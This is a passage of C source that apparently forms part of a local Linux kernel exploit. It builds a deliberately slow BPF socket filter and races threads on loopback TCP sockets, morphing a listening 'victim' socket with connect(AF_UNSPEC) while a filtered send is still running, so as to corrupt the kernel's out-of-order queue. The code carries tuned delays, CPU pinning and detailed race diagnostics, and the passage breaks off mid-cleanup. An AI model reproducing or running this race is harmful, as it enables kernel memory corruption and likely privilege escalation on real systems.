	size_t index = 0;
	size_t jump_over_hot;
	size_t classifier;
	unsigned int base_insns;
	unsigned int budget;
	unsigned int nlattr_loads;
	unsigned int mod_pads;
	unsigned int total;
	unsigned int i;

	if (x_divs > DISTINCT_MAX_X_DIVS)
		goto malformed;

	/*
	 * 4.19 optmem_max=20480 limits the migrated eBPF program to 2552 insns.
	 * SKF_AD_PAY_OFFSET costs 4 eBPF insns and is slightly faster per insn
	 * than SKF_AD_NLATTR (4 insns) + TXA + ADD = 6 eBPF insns, but NLATTR
	 * scans the linear payload as netlink attributes.  The first TCP skb
	 * on an empty write queue is linear up to 1408 bytes on this kernel,
	 * so the first data packet (payload 1401 bytes of type-1 4-byte nlattrs
	 * after 'P') makes each NLATTR call walk 350 attributes before the
	 * type mismatch (TCP doff 20/32) lets it return 0.
	 */
	base_insns = x_divs != 0U ? 53U + 5U * x_divs : 52U;
	if (base_insns >= DISTINCT_FILTER_EPROG_TARGET)
		goto malformed;
	budget = DISTINCT_FILTER_EPROG_TARGET - base_insns;
	nlattr_loads = budget / 6U;
	mod_pads = budget % 6U;

	total = 16U + 3U * nlattr_loads + mod_pads +
		(x_divs != 0U ? x_divs + 1U : 0U);
	if (total > BPF_MAXINSNS)
		goto malformed;
	program = calloc(total, sizeof(*program));
	if (program == NULL)
		return NULL;

	program[index++] = filter_instruction(BPF_LD | BPF_B | BPF_ABS,
						  0, 0, 12);
	program[index++] = filter_instruction(BPF_ALU | BPF_RSH | BPF_K,
						  0, 0, 4);
	program[index++] = filter_instruction(BPF_ALU | BPF_LSH | BPF_K,
						  0, 0, 2);
	program[index++] = filter_instruction(BPF_MISC | BPF_TAX, 0, 0, 0);
	program[index++] = filter_instruction(BPF_LD | BPF_W | BPF_LEN,
						  0, 0, 0);
	program[index++] = filter_instruction(BPF_JMP | BPF_JGT | BPF_X,
						  1, 0, 0);
	program[index++] = filter_instruction(BPF_RET | BPF_K, 0, 0,
						  UINT32_MAX);
	program[index++] = filter_instruction(BPF_LD | BPF_B | BPF_IND,
						  0, 0, 0);
	program[index++] = filter_instruction(BPF_JMP | BPF_JEQ | BPF_K,
						  1, 0, (uint32_t)'P');
	jump_over_hot = index++;

	for (i = 0; i < nlattr_loads; i++) {
		program[index++] = filter_instruction(BPF_MISC | BPF_TXA,
							  0, 0, 0);
		program[index++] = filter_instruction(BPF_ALU | BPF_ADD | BPF_K,
							  0, 0, 1);
		program[index++] = filter_instruction(BPF_LD | BPF_W | BPF_ABS,
							  0, 0, SKF_AD_OFF +
							  SKF_AD_NLATTR);
	}
	program[index++] = filter_instruction(BPF_LD | BPF_B | BPF_IND,
						  0, 0, 0);
	if (x_divs != 0U) {
		program[index++] = filter_instruction(BPF_LDX | BPF_IMM,
						  0, 0, 1);
		for (i = 0; i < x_divs; i++)
			program[index++] = filter_instruction(
				BPF_ALU | BPF_DIV | BPF_X, 0, 0, 0);
	}
	for (i = 0; i < mod_pads; i++)
		program[index++] = filter_instruction(BPF_ALU | BPF_MOD | BPF_K,
							  0, 0, UINT32_MAX);
	program[index++] = filter_instruction(BPF_ALU | BPF_LSH | BPF_K,
						  0, 0, 16);
	program[index++] = filter_instruction(BPF_RET | BPF_A, 0, 0, 0);

	classifier = index;
	if (classifier <= jump_over_hot + 1U ||
	    classifier - jump_over_hot - 1U > UINT32_MAX)
		goto malformed;
	program[jump_over_hot] = filter_instruction(BPF_JMP | BPF_JA, 0, 0,
		(uint32_t)(classifier - jump_over_hot - 1U));
	program[index++] = filter_instruction(BPF_JMP | BPF_JEQ | BPF_K,
						  0, 1, (uint32_t)'L');
	program[index++] = filter_instruction(BPF_RET | BPF_K, 0, 0, 0);
	program[index++] = filter_instruction(BPF_RET | BPF_K, 0, 0,
						  UINT32_MAX);
	if (index != total)
		goto malformed;
	hot_filter_length = (unsigned int)total;
	return program;

malformed:
	free(program);
	errno = EINVAL;
	return NULL;
}

static int distinct_make_victim(const struct sock_filter *filter,
				uint16_t port,
				struct sockaddr_in6 *bound_address)
{
	struct sockaddr_in6 address;
	socklen_t length = sizeof(*bound_address);
	int fd;
	int saved;
	int one = 1;
	int zero = 0;
	int timeout_ms = DISTINCT_RETAIN_TIMEOUT_MS;

	fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (fd < 0)
		return -errno;
	if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one)) != 0 ||
	    setsockopt(fd, IPPROTO_IPV6, IPV6_V6ONLY, &zero, sizeof(zero)) != 0 ||
	    setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one)) != 0 ||
	    setsockopt(fd, IPPROTO_TCP, TCP_DEFER_ACCEPT, &one, sizeof(one)) != 0 ||
	    setsockopt(fd, IPPROTO_TCP, TCP_USER_TIMEOUT, &timeout_ms,
		       sizeof(timeout_ms)) != 0) {
		saved = errno;
		goto failure;
	}
	memset(&address, 0, sizeof(address));
	address.sin6_family = AF_INET6;
	address.sin6_port = htons(port);
	address.sin6_addr = in6addr_any;
	if (bind(fd, (struct sockaddr *)&address, sizeof(address)) != 0 ||
	    listen(fd, 16) != 0) {
		saved = errno;
		goto failure;
	}
	saved = attach_hot_filter(fd, filter);
	if (saved != 0)
		goto failure;
	if (getsockname(fd, (struct sockaddr *)bound_address, &length) != 0) {
		saved = errno;
		goto failure;
	}
	bound_address->sin6_addr = in6addr_loopback;
	return fd;

failure:
	close(fd);
	return -saved;
}

static int distinct_make_q(uint16_t port,
			   struct sockaddr_in6 *bound_address)
{
	socklen_t length = sizeof(*bound_address);
	int fd;
	int one = 1;
	int timeout_ms = DISTINCT_RETAIN_TIMEOUT_MS;

	fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (fd < 0)
		return -errno;
	if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one)) != 0 ||
	    setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one)) != 0 ||
	    setsockopt(fd, IPPROTO_TCP, TCP_USER_TIMEOUT, &timeout_ms,
		       sizeof(timeout_ms)) != 0) {
		int saved = errno;

		close(fd);
		return -saved;
	}
	memset(bound_address, 0, sizeof(*bound_address));
	bound_address->sin6_family = AF_INET6;
	bound_address->sin6_port = htons(port);
	bound_address->sin6_addr = in6addr_loopback;
	if (bind(fd, (struct sockaddr *)bound_address,
		 sizeof(*bound_address)) != 0 ||
	    listen(fd, 8) != 0 ||
	    getsockname(fd, (struct sockaddr *)bound_address, &length) != 0) {
		int saved = errno;

		close(fd);
		return -saved;
	}
	return fd;
}

static void distinct_old_init(struct distinct_old_arg *argument,
			      uint16_t port, int cpu)
{
	memset(argument, 0, sizeof(*argument));
	atomic_init(&argument->ready, 0);
	atomic_init(&argument->go, 0);
	atomic_init(&argument->cancel, 0);
	atomic_init(&argument->armed, 0);
	atomic_init(&argument->done, 0);
	atomic_init(&argument->error, 0);
	argument->port = port;
	argument->cpu = cpu;
	argument->fd = -1;
}

static void *distinct_old_thread(void *opaque)
{
	struct distinct_old_arg *argument = opaque;
	struct sockaddr_in6 address;
	int error_number;

	(void)pthread_setname_np(pthread_self(), "distinct-old");
	error_number = pin_current_thread(argument->cpu);
	if (error_number != 0)
		goto failure;
	memset(&address, 0, sizeof(address));
	address.sin6_family = AF_INET6;
	address.sin6_addr = in6addr_loopback;
	address.sin6_port = htons(argument->port);
	argument->fd = socket(AF_INET6,
			      SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (argument->fd < 0) {
		error_number = errno;
		goto failure;
	}
	error_number = set_integer_option(argument->fd, IPPROTO_TCP,
					  TCP_NODELAY, 1);
	if (error_number != 0)
		goto failure;
	error_number = connect_until(argument->fd, (struct sockaddr *)&address,
				     sizeof(address),
				     deadline_after_ms(CONNECT_TIMEOUT_MS));
	if (error_number != 0)
		goto failure;
	atomic_store_explicit(&argument->ready, 1, memory_order_release);
	while (atomic_load_explicit(&argument->go, memory_order_acquire) == 0) {
		if (atomic_load_explicit(&argument->cancel,
					 memory_order_relaxed) != 0 || stopping()) {
			error_number = ECANCELED;
			goto failure;
		}
		cpu_relax_local();
	}
	if (atomic_load_explicit(&argument->cancel,
				 memory_order_acquire) != 0) {
		error_number = ECANCELED;
		goto failure;
	}
	{
		unsigned char payload[DISTINCT_OLD_PAYLOAD_LEN];
		size_t payload_index;
		clockid_t thread_clock;
		struct timespec cpu_ts;

		payload[0] = (unsigned char)'P';
		for (payload_index = 1;
		     payload_index + 3 < sizeof(payload);
		     payload_index += 4) {
			payload[payload_index + 0] = 4;
			payload[payload_index + 1] = 0;
			payload[payload_index + 2] = 1;
			payload[payload_index + 3] = 0;
		}
		argument->armed_cpu_ns = 0;
		if (pthread_getcpuclockid(pthread_self(), &thread_clock) == 0 &&
		    clock_gettime(thread_clock, &cpu_ts) == 0)
			argument->armed_cpu_ns =
				(uint64_t)cpu_ts.tv_sec * UINT64_C(1000000000) +
				(uint64_t)cpu_ts.tv_nsec;
		argument->armed_ns = monotonic_ns();
		atomic_store_explicit(&argument->armed, 1, memory_order_release);
		error_number = send_once(argument->fd, payload, sizeof(payload));
	}
	argument->send_return_ns = monotonic_ns();
	if (error_number != 0)
		atomic_store_explicit(&argument->error, error_number,
				      memory_order_release);
	atomic_store_explicit(&argument->done, 1, memory_order_release);
	return NULL;

failure:
	atomic_store_explicit(&argument->error,
			      error_number != 0 ? error_number : EIO,
			      memory_order_release);
	atomic_store_explicit(&argument->ready, 1, memory_order_release);
	atomic_store_explicit(&argument->armed, 1, memory_order_release);
	atomic_store_explicit(&argument->done, 1, memory_order_release);
	return NULL;
}

static void distinct_lane_init(struct distinct_dual_lane *lane, int fd,
			       int cpu, bool sender,
			       const struct sockaddr_in6 *destination,
			       struct distinct_old_arg *old)
{
	memset(lane, 0, sizeof(*lane));
	atomic_init(&lane->ready, 0);
	atomic_init(&lane->go, 0);
	atomic_init(&lane->cancel, 0);
	atomic_init(&lane->done, 0);
	lane->fd = fd;
	lane->accepted_fd = -1;
	lane->cpu = cpu;
	lane->sender = sender;
	lane->destination = *destination;
	lane->old = old;
	lane->early_l = -1;
	lane->early_v = -1;
	lane->late_l = -1;
	lane->late_v = -1;
}

static void distinct_sample_v(struct distinct_dual_lane *lane, ssize_t sent,
			      bool early)
{
	if (early)
		lane->early_v = sent;
	else
		lane->late_v = sent;
	if (sent != (ssize_t)OOO_LEN)
		return;
	lane->v_done = true;
	lane->l_before_v = lane->l_done;
	lane->peer_inflight_at_v =
		atomic_load_explicit(&lane->old->done,
				     memory_order_acquire) == 0;
	lane->peer_inflight_sampled = true;
}

static int distinct_lane_connect_until(int fd,
				       const struct sockaddr *address,
				       socklen_t address_length,
				       uint64_t deadline_ns)
{
	unsigned int fast_attempts = 0;

	for (;;) {
		int result = connect(fd, address, address_length);

		if (result == 0 || (result < 0 && errno == EISCONN))
			return 0;
		if (result < 0 && errno != EINPROGRESS && errno != EALREADY &&
		    errno != EINTR)
			return errno;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return ETIMEDOUT;
		if (fast_attempts >= DISTINCT_FAST_CONNECTS)
			break;
		fast_attempts++;
		cpu_relax_local();
	}

	for (;;) {
		struct pollfd descriptor = { .fd = fd, .events = POLLOUT };
		uint64_t now = monotonic_ns();
		uint64_t remaining_ns;
		int timeout_ms;
		int result;
		int socket_error = 0;
		socklen_t error_length = sizeof(socket_error);

		if (interrupted != 0 || now >= deadline_ns)
			return ETIMEDOUT;
		remaining_ns = deadline_ns - now;
		timeout_ms = (int)((remaining_ns + UINT64_C(999999)) /
				   UINT64_C(1000000));
		if (timeout_ms < 1)
			timeout_ms = 1;
		result = poll(&descriptor, 1, timeout_ms);
		if (result < 0) {
			if (errno == EINTR)
				continue;
			return errno;
		}
		if (result == 0)
			return ETIMEDOUT;
		if (getsockopt(fd, SOL_SOCKET, SO_ERROR, &socket_error,
			       &error_length) != 0)
			return errno;
		return socket_error;
	}
}

static void *distinct_dual_thread(void *opaque)
{
	struct distinct_dual_lane *lane = opaque;
	unsigned char lost[LOST_LEN];
	unsigned char victim_data[OOO_LEN];
	int result;
	int saved;

	(void)pthread_setname_np(pthread_self(),
				lane->sender ? "distinct-q" : "distinct-v");
	lane->final_error = pin_current_thread(lane->cpu);
	if (lane->final_error != 0)
		goto out;
	memset(lost, 'L', sizeof(lost));
	memset(victim_data, 'V', sizeof(victim_data));
	atomic_store_explicit(&lane->ready, 1, memory_order_release);
	while (atomic_load_explicit(&lane->go, memory_order_acquire) == 0) {
		if (atomic_load_explicit(&lane->cancel,
					 memory_order_relaxed) != 0 || stopping()) {
			lane->final_error = ECANCELED;
			goto out;
		}
		cpu_relax_local();
	}
	if (atomic_load_explicit(&lane->cancel, memory_order_acquire) != 0) {
		lane->final_error = ECANCELED;
		goto out;
	}
	while (!stopping() && monotonic_ns() < lane->start_ns)
		cpu_relax_local();
	lane->connect_start_ns = monotonic_ns();
	if (lane->listener) {
		int accepted;
		int one = 1;

		for (;;) {
			accepted = accept4(lane->fd, NULL, NULL,
					   SOCK_NONBLOCK | SOCK_CLOEXEC);
			if (accepted >= 0)
				break;
			saved = errno;
			if (saved != EAGAIN && saved != EWOULDBLOCK &&
			    saved != EINTR) {
				lane->connect_return_ns = monotonic_ns();
				lane->first_connect_errno = saved;
				lane->final_error = saved;
				goto out;
			}
			if (atomic_load_explicit(&lane->cancel,
						 memory_order_relaxed) != 0 ||
			    stopping()) {
				lane->final_error = ECANCELED;
				goto out;
			}
			if (monotonic_ns() >= lane->deadline_ns) {
				lane->final_error = ETIMEDOUT;
				goto out;
			}
			cpu_relax_local();
		}
		lane->accept_ns = monotonic_ns();
		for (;;) {
			struct tcp_info info;
			socklen_t info_len = sizeof(info);

			memset(&info, 0, sizeof(info));
			if (getsockopt(accepted, IPPROTO_TCP, TCP_INFO, &info,
				       &info_len) == 0 &&
			    info.tcpi_state == TCP_ESTABLISHED)
				break;
			if (atomic_load_explicit(&lane->cancel,
						 memory_order_relaxed) != 0 ||
			    stopping()) {
				close(accepted);
				lane->final_error = ECANCELED;
				goto out;
			}
			if (monotonic_ns() >= lane->deadline_ns) {
				close(accepted);
				lane->final_error = ETIMEDOUT;
				goto out;
			}
			cpu_relax_local();
		}
		lane->establish_ns = monotonic_ns();
		(void)setsockopt(accepted, IPPROTO_TCP, TCP_NODELAY, &one,
				 sizeof(one));
		lane->accepted_fd = accepted;
		lane->connect_return_ns = monotonic_ns();
		lane->first_connect_errno = 0;
		lane->connected_ns = lane->connect_return_ns;
		lane->early_l = send(accepted, lost, sizeof(lost),
				     MSG_DONTWAIT | MSG_NOSIGNAL);
		lane->l_send_ns = monotonic_ns();
		lane->l_done = lane->early_l == (ssize_t)sizeof(lost);
		{
			ssize_t vsent = send(accepted, victim_data,
					     sizeof(victim_data),
					     MSG_DONTWAIT | MSG_NOSIGNAL);
			lane->v_send_ns = monotonic_ns();
			distinct_sample_v(lane, vsent, true);
		}
		if (!lane->l_done || !lane->v_done)
			lane->final_error = errno != 0 ? errno : EIO;
		goto out;
	}
	result = connect(lane->fd,
			 (const struct sockaddr *)&lane->destination,
			 sizeof(lane->destination));
	saved = result == 0 ? 0 : errno;
	lane->connect_return_ns = monotonic_ns();
	lane->first_connect_errno = saved;
	if (result != 0 && saved != EINPROGRESS && saved != EALREADY &&
	    saved != EINTR && saved != EISCONN) {
		lane->final_error = saved;
		goto out;
	}
	if (lane->sender) {
		lane->early_l = send(lane->fd, lost, sizeof(lost),
				     MSG_DONTWAIT | MSG_NOSIGNAL);
		lane->l_done = lane->early_l == (ssize_t)sizeof(lost);
		distinct_sample_v(lane,
			send(lane->fd, victim_data, sizeof(victim_data),
			     MSG_DONTWAIT | MSG_NOSIGNAL), true);
	}
	lane->final_error = distinct_lane_connect_until(
		lane->fd, (const struct sockaddr *)&lane->destination,
		sizeof(lane->destination), lane->deadline_ns);
	if (lane->final_error != 0)
		goto out;
	lane->connected_ns = monotonic_ns();
	if (lane->sender && !lane->l_done) {
		lane->late_l = send(lane->fd, lost, sizeof(lost),
				    MSG_DONTWAIT | MSG_NOSIGNAL);
		lane->l_done = lane->late_l == (ssize_t)sizeof(lost);
	}
	if (lane->sender && lane->l_done && !lane->v_done)
		distinct_sample_v(lane,
			send(lane->fd, victim_data, sizeof(victim_data),
			     MSG_DONTWAIT | MSG_NOSIGNAL), false);
	if (lane->sender && (!lane->l_done || !lane->v_done))
		lane->final_error = errno != 0 ? errno : EIO;

out:
	atomic_store_explicit(&lane->ready, 1, memory_order_release);
	atomic_store_explicit(&lane->done, 1, memory_order_release);
	return NULL;
}

static bool distinct_wait_lanes(struct distinct_dual_lane *v_lane,
				struct distinct_dual_lane *q_lane,
				atomic_int *field_v, atomic_int *field_q,
				uint64_t deadline_ns)
{
	while (atomic_load_explicit(field_v, memory_order_acquire) == 0 ||
	       atomic_load_explicit(field_q, memory_order_acquire) == 0) {
		(void)v_lane;
		(void)q_lane;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return false;
		cpu_relax_local();
	}
	return true;
}

static int distinct_run_dual_race(const struct distinct_config *config,
				  const struct sock_filter *filter,
				  int old_cpu, int morph_cpu, int v_cpu,
				  int q_cpu,
				  struct distinct_race_result *result)
{
	unsigned int attempt;

	memset(result, 0, sizeof(*result));
	result->victim_fd = -1;
	result->q_fd = -1;
	result->old_fd = -1;
	for (attempt = 1; attempt <= config->attempts && !stopping(); attempt++) {
		unsigned int attempt_delay_us;
		uint64_t attempt_lead_ns;
		uint64_t morph_done_ns = 0;
		uint64_t lanes_go_ns = 0;
		struct sockaddr_in6 victim_address;
		struct sockaddr_in6 q_address;
		struct sockaddr unspecified = { .sa_family = AF_UNSPEC };
		struct distinct_old_arg old;
		struct distinct_dual_lane v_lane;
		struct distinct_dual_lane q_lane;
		pthread_t old_thread_id;
		pthread_t v_thread_id;
		pthread_t q_thread_id;
		uint64_t start_ns;
		uint64_t deadline_ns;
		unsigned int victim_ooo = 0;
		unsigned int victim_ooo_peak = 0;
		uint64_t vooo_seen_ns = 0;
		int vooo_seen_olddone = 1;
		unsigned int victim_ooo_after = 0;
		unsigned int victim_rmem = UINT_MAX;
		unsigned int victim_backlog = UINT_MAX;
		int victim_fd = -1;
		int q_fd = -1;
		int info_error = 0;
		int post_info_error = 0;
		int rmem_error = 0;
		int thread_error;
		bool old_started = false;
		bool v_started = false;
		bool q_started = false;
		bool old_joined = false;
		bool v_joined = false;
		bool q_joined = false;
		bool lanes_ready = false;
		bool lanes_done = false;
		bool morphed = false;
		bool candidate_gate;
		bool root_gate;
		bool usable_gate;
		bool connected;
		uint16_t victim_port = (uint16_t)(DISTINCT_BASE_PORT + config->port_offset +
						   attempt - 1U);
		uint16_t q_port = (uint16_t)(DISTINCT_BASE_PORT +
						DISTINCT_PORT_GAP + config->port_offset +
						attempt - 1U);

		attempt_delay_us = config->delay_us +
			(attempt - 1U) * config->delay_step_us;
		attempt_lead_ns = (uint64_t)config->lead_ns +
			(uint64_t)(attempt - 1U) * config->lead_step_ns;

		{
			int pin_error = pin_current_thread(morph_cpu);
			if (pin_error != 0) {
				fprintf(stderr,
					"diag: gate pin morph failed a=%u/%u cpu=%d errno=%d\n",
					attempt, config->attempts, morph_cpu, pin_error);
				return pin_error;
			}
		}
		fprintf(stderr, "diag: gate attempt begin a=%u/%u delay=%u\n",
			attempt, config->attempts, attempt_delay_us);
		victim_fd = distinct_make_victim(filter, victim_port,
						 &victim_address);
		if (victim_fd < 0) {
			info_error = -victim_fd;
			victim_fd = -1;
			goto safe_round_done;
		}
		q_fd = distinct_make_q(q_port, &q_address);
		if (q_fd < 0) {
			info_error = -q_fd;
			q_fd = -1;
			goto safe_round_done;
		}
		distinct_old_init(&old, ntohs(victim_address.sin6_port), old_cpu);
		distinct_lane_init(&v_lane, victim_fd, v_cpu, false, &q_address,
				   &old);
		distinct_lane_init(&q_lane, q_fd, q_cpu, true, &victim_address,
				   &old);
		q_lane.listener = true;
		thread_error = pthread_create(&v_thread_id, NULL,
					      distinct_dual_thread, &v_lane);
		if (thread_error != 0) {
			info_error = thread_error;
			goto safe_round_done;
		}
		v_started = true;
		thread_error = pthread_create(&q_thread_id, NULL,
					      distinct_dual_thread, &q_lane);
		if (thread_error != 0) {
			info_error = thread_error;
			goto safe_round_done;
		}
		q_started = true;
		lanes_ready = distinct_wait_lanes(
			&v_lane, &q_lane, &v_lane.ready, &q_lane.ready,
			deadline_after_ms(BARRIER_TIMEOUT_MS));
		if (!lanes_ready) {
			info_error = ETIMEDOUT;
			goto safe_round_done;
		}
		thread_error = pthread_create(&old_thread_id, NULL,
					      distinct_old_thread, &old);
		if (thread_error != 0) {
			info_error = thread_error;
			goto safe_round_done;
		}
		old_started = true;
		if (!distinct_wait_nonzero(&old.ready,
					   deadline_after_ms(BARRIER_TIMEOUT_MS)) ||
		    atomic_load_explicit(&old.error, memory_order_acquire) != 0) {
			info_error = atomic_load_explicit(&old.error,
						  memory_order_acquire);
			if (info_error == 0)
				info_error = ETIMEDOUT;
			goto safe_round_done;
		}
		atomic_store_explicit(&old.go, 1, memory_order_release);
		if (!distinct_wait_nonzero(&old.armed,
					   deadline_after_ms(BARRIER_TIMEOUT_MS))) {
			info_error = ETIMEDOUT;
			goto safe_round_done;
		}
		{
			clockid_t old_thread_clock;
			bool clock_ok = pthread_getcpuclockid(old_thread_id,
							      &old_thread_clock) == 0;
			if (clock_ok && old.armed_cpu_ns != 0) {
				uint64_t target = old.armed_cpu_ns +
					(uint64_t)attempt_delay_us * UINT64_C(1000);
				uint64_t wait_deadline = deadline_after_ms(CONNECT_TIMEOUT_MS);

				for (;;) {
					struct timespec cpu_ts;
					uint64_t cpu_ns = 0;

					if (clock_gettime(old_thread_clock, &cpu_ts) == 0)
						cpu_ns =
							(uint64_t)cpu_ts.tv_sec *
							UINT64_C(1000000000) +
							(uint64_t)cpu_ts.tv_nsec;
					if (cpu_ns >= target)
						break;
					if (stopping() ||
					    monotonic_ns() >= wait_deadline) {
						info_error = ETIMEDOUT;
						goto safe_round_done;
					}
					cpu_relax_local();
				}
			} else {
				busy_wait_us(attempt_delay_us);
			}
		}
		if (atomic_load_explicit(&old.done, memory_order_acquire) != 0) {
			info_error = EAGAIN;
			goto safe_round_done;
		}
		if (connect(victim_fd, &unspecified, sizeof(unspecified)) != 0) {
			info_error = errno;
			goto safe_round_done;
		}
		morph_done_ns = monotonic_ns();
		morphed = true;
		result->quarantine_required = true;
		{
			int zero = 0;

			/* TCP_DEFER_ACCEPT left on the morphed socket delays the
			 * active SYN-ACK handshake by ~200 ms on this kernel. */
			if (setsockopt(victim_fd, IPPROTO_TCP,
				       TCP_DEFER_ACCEPT, &zero,
				       sizeof(zero)) != 0) {
				info_error = errno;
				fprintf(stderr,
					"diag: gate clear defer failed a=%u/%u errno=%d\n",
					attempt, config->attempts, info_error);
				goto safe_round_done;
			}
		}
		lanes_go_ns = monotonic_ns();
		start_ns = lanes_go_ns + attempt_lead_ns;
		deadline_ns = deadline_after_ms(CONNECT_TIMEOUT_MS);
		v_lane.start_ns = start_ns + config->v_lag_ns;
		q_lane.start_ns = start_ns + config->q_lag_ns;
		v_lane.deadline_ns = deadline_ns;
		q_lane.deadline_ns = deadline_ns;
		atomic_store_explicit(&v_lane.go, 1, memory_order_release);
		atomic_store_explicit(&q_lane.go, 1, memory_order_release);
		/* Read victim OOO as soon as V lands, before old finishes and
		 * purges the shallow-copied tree. Join/wait latency otherwise
		 * lets the purge happen first and turns vooo into 0. */
		while (!stopping() && monotonic_ns() < deadline_ns) {
			unsigned int sample_ooo = 0;

			if (atomic_load_explicit(&old.done,
						 memory_order_acquire) != 0)
				break;
			if (read_ooo_packets(victim_fd, &sample_ooo) == 0 &&
			    sample_ooo != 0U) {
				victim_ooo_peak = sample_ooo;
				vooo_seen_ns = monotonic_ns();
				vooo_seen_olddone = atomic_load_explicit(
					&old.done, memory_order_acquire);
				break;
			}
			if (atomic_load_explicit(&q_lane.done,
						 memory_order_acquire) != 0 &&
			    !q_lane.v_done)
				break;
			cpu_relax_local();
		}
		lanes_done = distinct_wait_lanes(
			&v_lane, &q_lane, &v_lane.done, &q_lane.done,
			deadline_ns);
		if (!lanes_done) {
			atomic_store_explicit(&v_lane.cancel, 1,
					      memory_order_release);
			atomic_store_explicit(&q_lane.cancel, 1,
					      memory_order_release);
		}
		(void)pthread_join(v_thread_id, NULL);
		v_joined = true;
		(void)pthread_join(q_thread_id, NULL);
		q_joined = true;
		if (q_lane.accepted_fd >= 0) {
			if (q_fd >= 0)
				(void)close(q_fd);
			q_fd = q_lane.accepted_fd;
			q_lane.accepted_fd = -1;
		}
		info_error = read_ooo_packets(victim_fd, &victim_ooo);
		candidate_gate = q_lane.v_done &&
			q_lane.peer_inflight_sampled &&
			q_lane.peer_inflight_at_v &&
			victim_ooo_peak != 0U && vooo_seen_olddone == 0;
		connected = v_lane.final_error == 0 && q_lane.final_error == 0;
		usable_gate = candidate_gate && connected && q_lane.l_before_v;
		if (usable_gate) {
			int shield_error = set_integer_option(
				victim_fd, IPPROTO_IPV6, IPV6_MINHOPCOUNT, 200);

			if (shield_error != 0)
				distinct_quarantine(
					"IPv6 reset shield failed after candidate gate",
					false);
			if (!distinct_wait_nonzero(
					&old.done,
					deadline_after_ms(BARRIER_TIMEOUT_MS)) ||
			    atomic_load_explicit(&old.error,
						 memory_order_acquire) != 0)
				distinct_quarantine(
					"old child-purge completion failed", false);
			(void)pthread_join(old_thread_id, NULL);
			old_joined = true;
			post_info_error = read_ooo_packets(victim_fd,
							   &victim_ooo_after);
			rmem_error = read_socket_meminfo(victim_fd, &victim_rmem,
							 &victim_backlog);
		}
		root_gate = usable_gate && post_info_error == 0 &&
			victim_ooo_after == 0U && rmem_error == 0 &&
			victim_rmem == 0U && victim_backlog == 0U;
		usable_gate = root_gate;
		if (!usable_gate) {
			double old_send_us = 0.0, morph_rel_us = 0.0;
			double qs_rel_us = 0.0, qc_rel_us = 0.0;
			double qr_rel_us = 0.0;
			double qacc_us = 0.0, qest_us = 0.0, ql_us = 0.0;
			double qv_us = 0.0, vdone_us = 0.0, read_us = 0.0;
			uint64_t base_ns = old.armed_ns;

			if (base_ns != 0) {
				if (old.send_return_ns >= base_ns)
					old_send_us =
						(double)(old.send_return_ns - base_ns) / 1000.0;
				if (morph_done_ns >= base_ns)
					morph_rel_us =
						(double)(morph_done_ns - base_ns) / 1000.0;
				if (q_lane.connect_start_ns >= base_ns)
					qs_rel_us =
						(double)(q_lane.connect_start_ns - base_ns) / 1000.0;
				if (q_lane.connect_return_ns >= base_ns)
					qr_rel_us =
						(double)(q_lane.connect_return_ns - base_ns) / 1000.0;
				if (q_lane.connected_ns >= base_ns)
					qc_rel_us =
						(double)(q_lane.connected_ns - base_ns) / 1000.0;
				if (q_lane.accept_ns >= base_ns)
					qacc_us =
						(double)(q_lane.accept_ns - base_ns) / 1000.0;
				if (q_lane.establish_ns >= base_ns)
					qest_us =
						(double)(q_lane.establish_ns - base_ns) / 1000.0;
				if (q_lane.l_send_ns >= base_ns)
					ql_us =
						(double)(q_lane.l_send_ns - base_ns) / 1000.0;
				if (q_lane.v_send_ns >= base_ns)
					qv_us =
						(double)(q_lane.v_send_ns - base_ns) / 1000.0;
				if (v_lane.connected_ns >= base_ns)
					vdone_us =
						(double)(v_lane.connected_ns - base_ns) / 1000.0;
				if (vooo_seen_ns >= base_ns)
					read_us =
						(double)(vooo_seen_ns - base_ns) / 1000.0;
			}
			fprintf(stderr,
				"diag: gate miss a=%u/%u delay=%u lead=%llu "
				"err=%d olddone=%d olderr=%d send_us=%.1f "
				"morph_us=%.1f qstart_us=%.1f qret_us=%.1f qconn_us=%.1f "
				"lv=%d vv=%d l_before_v=%d inflight=%d/%d vflag=%d "
				"qerr=%d verr=%d early_l=%zd early_v=%zd late_l=%zd late_v=%zd "
				"qacc_us=%.1f qest_us=%.1f ql_us=%.1f qv_us=%.1f "
				"vdone_us=%.1f read_us=%.1f vooo_peak=%u seen_old=%d "
				"vooo=%u vooo2=%u rmem=%u/%u rerr=%d perr=%d\n",
				attempt, config->attempts, attempt_delay_us,
				(unsigned long long)attempt_lead_ns,
				info_error, atomic_load_explicit(&old.done, memory_order_acquire),
				atomic_load_explicit(&old.error, memory_order_acquire),
				old_send_us, morph_rel_us, qs_rel_us, qr_rel_us,
				qc_rel_us, q_lane.l_done ? 1 : 0,
				q_lane.v_done ? 1 : 0, q_lane.l_before_v ? 1 : 0,
				q_lane.peer_inflight_sampled ? 1 : 0,
				q_lane.peer_inflight_at_v ? 1 : 0,
				v_lane.v_done ? 1 : 0, q_lane.final_error,
				v_lane.final_error, q_lane.early_l, q_lane.early_v,
				q_lane.late_l, q_lane.late_v, qacc_us, qest_us,
				ql_us, qv_us, vdone_us, read_us,
				victim_ooo_peak, vooo_seen_olddone,
				victim_ooo, victim_ooo_after, victim_rmem,
				victim_backlog, rmem_error, post_info_error);
			goto safe_round_done;
		}

		result->hazardous = true;
		result->used_delay_us = attempt_delay_us;
		result->used_lead_ns = (unsigned int)attempt_lead_ns;
		result->victim_fd = victim_fd;
		result->q_fd = q_fd;
		result->old_fd = old.fd;
		result->attempt = attempt;
		result->victim_ooo = victim_ooo;
		return 0;

safe_round_done:
		if (!morphed && !stopping())
			fprintf(stderr,
				"diag: gate setup fail a=%u/%u delay=%u lead=%llu err=%d\n",
				attempt, config->attempts, attempt_delay_us,
				(unsigned long long)attempt_lead_ns, info_error);
		if (v_started && !v_joined) {
			atomic_store_explicit(&v_lane.cancel, 1,
					      memory_order_release);
			atomic_store_explicit(&v_lane.go, 1, memory_order_release);
